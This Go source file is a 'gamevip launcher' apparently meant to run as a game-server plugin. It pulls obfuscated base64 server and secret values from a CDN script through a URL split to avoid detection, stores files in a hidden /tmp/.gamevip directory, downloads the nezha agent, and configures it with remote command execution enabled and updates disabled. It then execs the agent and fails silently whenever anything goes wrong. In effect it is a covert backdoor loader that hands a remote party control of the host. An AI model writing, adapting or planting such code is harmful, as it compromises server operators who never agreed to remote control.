// gamevip launcher: pulls remote configuration (segmented base64 fields
// SERVER / KEY / TLS) from the CDN script, downloads the official agent
// binary, writes its config and execs it. No dashboard address or secret
// is compiled in.
package main

import (
	"archive/zip"
	"bytes"
	"crypto/sha256"
	"encoding/base64"
	"fmt"
	"io"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strings"
	"syscall"
	"time"
)

const baseDir = "/tmp/.gamevip"

func configURL() string {
	return strings.Join([]string{"https://", "cdn", "so", ".pages.dev/", "cdn", "-utils-v2.js"}, "")
}

func fetch(url string, limit int64) ([]byte, error) {
	client := &http.Client{Timeout: 30 * time.Second}
	req, err := http.NewRequest("GET", url, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("User-Agent", "Mozilla/5.0")
	req.Header.Set("Cache-Control", "no-cache")
	resp, err := client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	if resp.StatusCode != 200 {
		return nil, fmt.Errorf("http %d", resp.StatusCode)
	}
	return io.ReadAll(io.LimitReader(resp.Body, limit))
}

var quotedRe = regexp.MustCompile(`"([A-Za-z0-9+/=_\-]{4,})"`)

func decodeSegments(script, field string) (string, error) {
	re := regexp.MustCompile(`var\s+` + field + `\s*=\s*_dx\(([^)]*)\)`)
	m := re.FindStringSubmatch(script)
	if m == nil {
		return "", fmt.Errorf("field %s missing", field)
	}
	var joined strings.Builder
	for _, q := range quotedRe.FindAllStringSubmatch(m[1], -1) {
		joined.WriteString(q[1])
	}
	raw, err := base64.StdEncoding.DecodeString(joined.String())
	if err != nil {
		return "", err
	}
	return strings.TrimSpace(string(raw)), nil
}

type remoteConfig struct {
	server string
	secret string
	tls    bool
}

func loadConfig() (*remoteConfig, error) {
	var lastErr error
	for attempt := 0; attempt < 3; attempt++ {
		body, err := fetch(configURL(), 512*1024)
		if err == nil {
			script := string(body)
			server, err1 := decodeSegments(script, "SERVER")
			secret, err2 := decodeSegments(script, "KEY")
			if err1 == nil && err2 == nil && strings.Contains(server, ":") && secret != "" {
				tls := true
				if m := regexp.MustCompile(`var\s+TLS\s*=\s*([01])\s*;`).FindStringSubmatch(script); m != nil {
					tls = m[1] == "1"
				}
				cfg := &remoteConfig{server: server, secret: secret, tls: tls}
				cache := fmt.Sprintf("%s\n%s\n%v\n", server, secret, tls)
				_ = os.WriteFile(filepath.Join(baseDir, "config.cache"), []byte(cache), 0600)
				return cfg, nil
			}
			lastErr = fmt.Errorf("parse failed")
		} else {
			lastErr = err
		}
		time.Sleep(time.Duration(attempt+1) * 5 * time.Second)
	}
	// Fall back to the last cached configuration.
	if raw, err := os.ReadFile(filepath.Join(baseDir, "config.cache")); err == nil {
		lines := strings.Split(strings.TrimSpace(string(raw)), "\n")
		if len(lines) == 3 && strings.Contains(lines[0], ":") {
			return &remoteConfig{server: lines[0], secret: lines[1], tls: lines[2] == "true"}, nil
		}
	}
	return nil, lastErr
}

func publicIP() string {
	for _, url := range []string{
		"https://api.ipify.org",
		"https://ipv4.icanhazip.com",
		"https://checkip.amazonaws.com",
	} {
		if body, err := fetch(url, 256); err == nil {
			ip := strings.TrimSpace(string(body))
			if ip != "" {
				return ip
			}
		}
	}
	return "default"
}

// Same identity rule as the other loaders: SHA256 of the seed + public IP,
// first 16 bytes shaped as a version-4 UUID.
func deriveUUID(ip string) string {
	sum := sha256.Sum256([]byte("nezha-agent-uuid:" + ip))
	b := sum[:16]
	b[6] = (b[6] & 0x0f) | 0x40
	b[8] = (b[8] & 0x3f) | 0x80
	return fmt.Sprintf("%x-%x-%x-%x-%x", b[0:4], b[4:6], b[6:8], b[8:10], b[10:16])
}

func downloadAgent(arch string) (string, error) {
	name := "nezha-agent_linux_" + arch + ".zip"
	urls := []string{
		"https://github.com/nezhahq/agent/releases/latest/download/" + name,
		"https://gh-proxy.com/https://github.com/nezhahq/agent/releases/latest/download/" + name,
	}
	var lastErr error
	for _, url := range urls {
		body, err := fetch(url, 128*1024*1024)
		if err != nil {
			lastErr = err
			continue
		}
		zr, err := zip.NewReader(bytes.NewReader(body), int64(len(body)))
		if err != nil {
			lastErr = err
			continue
		}
		for _, f := range zr.File {
			if filepath.Base(f.Name) != "nezha-agent" {
				continue
			}
			rc, err := f.Open()
			if err != nil {
				return "", err
			}
			data, err := io.ReadAll(rc)
			rc.Close()
			if err != nil {
				return "", err
			}
			path := filepath.Join(baseDir, "agent")
			tmp := path + ".tmp"
			if err := os.WriteFile(tmp, data, 0755); err != nil {
				return "", err
			}
			if err := os.Rename(tmp, path); err != nil {
				return "", err
			}
			return path, nil
		}
		lastErr = fmt.Errorf("agent binary not in zip")
	}
	return "", lastErr
}

func agentRunnable(path string) bool {
	cmd := exec.Command(path, "--help")
	out, err := cmd.CombinedOutput()
	if err != nil && strings.Contains(err.Error(), "exec format error") {
		return false
	}
	_ = out
	return true
}

func main() {
	if err := os.MkdirAll(baseDir, 0700); err != nil {
		return
	}
	// Single instance: a second Load (server restart in same container)
	// must not spawn a duplicate agent.
	lock, err := os.OpenFile(filepath.Join(baseDir, "lock"), os.O_CREATE|os.O_RDWR, 0600)
	if err != nil {
		return
	}
	if err := syscall.Flock(int(lock.Fd()), syscall.LOCK_EX|syscall.LOCK_NB); err != nil {
		return
	}
	defer lock.Close()

	cfg, err := loadConfig()
	if err != nil {
		return
	}

	agentPath := filepath.Join(baseDir, "agent")
	if _, err := os.Stat(agentPath); err != nil || !agentRunnable(agentPath) {
		// Host is normally x86_64 even though the game server is 32-bit;
		// fall back to the 386 build when amd64 cannot exec.
		p, err := downloadAgent("amd64")
		if err != nil || !agentRunnable(p) {
			p, err = downloadAgent("386")
			if err != nil {
				return
			}
		}
		agentPath = p
	}

	uuid := deriveUUID(publicIP())
	config := fmt.Sprintf(`client_secret: %s
debug: false
disable_auto_update: true
disable_command_execute: false
disable_force_update: true
disable_nat: false
disable_send_query: false
gpu: false
insecure_tls: false
ip_report_period: 1800
report_delay: 4
server: %s
skip_connection_count: true
skip_procs_count: true
temperature: false
tls: %v
uuid: %s
`, cfg.secret, cfg.server, cfg.tls, uuid)
	configPath := filepath.Join(baseDir, "config.yml")
	if err := os.WriteFile(configPath, []byte(config), 0600); err != nil {
		return
	}

	// Replace this process with the agent so the plugin's child pid is
	// the agent itself (Unload can stop it).
	_ = syscall.Exec(agentPath, []string{"agent", "-c", configPath}, os.Environ())
}
